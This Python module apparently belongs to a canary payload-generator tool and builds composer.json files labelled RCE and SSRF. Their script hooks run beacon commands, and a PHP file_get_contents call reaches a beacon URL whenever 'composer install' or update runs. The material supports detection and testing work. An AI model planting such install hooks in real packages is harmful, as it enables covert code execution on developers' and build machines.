"""PHP Composer package manager payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class ComposerCombined(BaseGenerator):
    category = "composer"
    name = "combined"
    description = "Combined RCE + SSRF in single composer.json"
    tags = ["rce", "ssrf", "package-manager", "composer", "php", "combined"]
    output_file = "composer.json"

    def generate(self):
        content = f"""{{
    "name": "vendor/canary-package",
    "description": "Canary test package",
    "type": "library",
    "require": {{
        "php": ">=7.4"
    }},
    "repositories": [
        {{
            "type": "composer",
            "url": "{self.beacon.url("composer", "repo")}"
        }}
    ],
    "scripts": {{
        "pre-install-cmd": "{self.beacon.cmd("composer", "pre-install")}",
        "post-install-cmd": [
            "@php -r \\"file_get_contents('{self.beacon.url("composer", "script")}');\\"",
            "{self.beacon.cmd("composer", "post-install")}"
        ],
        "pre-update-cmd": "{self.beacon.cmd("composer", "pre-update")}",
        "post-update-cmd": "{self.beacon.cmd("composer", "post-update")}"
    }}
}}
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "composer install (triggers RCE via scripts, SSRF via repo)"


@register
class ComposerScript(BaseGenerator):
    category = "composer"
    name = "script"
    description = "RCE via composer script hook"
    tags = ["rce", "package-manager", "composer", "php"]
    template = "composer/composer.json.j2"
    output_file = "composer.json"

    def get_template_context(self):
        ctx = super().get_template_context()
        ctx["use_script"] = True
        return ctx

    def trigger_command(self) -> str:
        return "composer install"


@register
class ComposerRepo(BaseGenerator):
    category = "composer"
    name = "repo"
    description = "SSRF via custom repository URL"
    tags = ["ssrf", "package-manager", "composer", "php"]
    template = "composer/composer.json.j2"
    output_file = "composer.json"

    def get_template_context(self):
        ctx = super().get_template_context()
        ctx["use_repo"] = True
        return ctx

    def trigger_command(self) -> str:
        return "composer install"
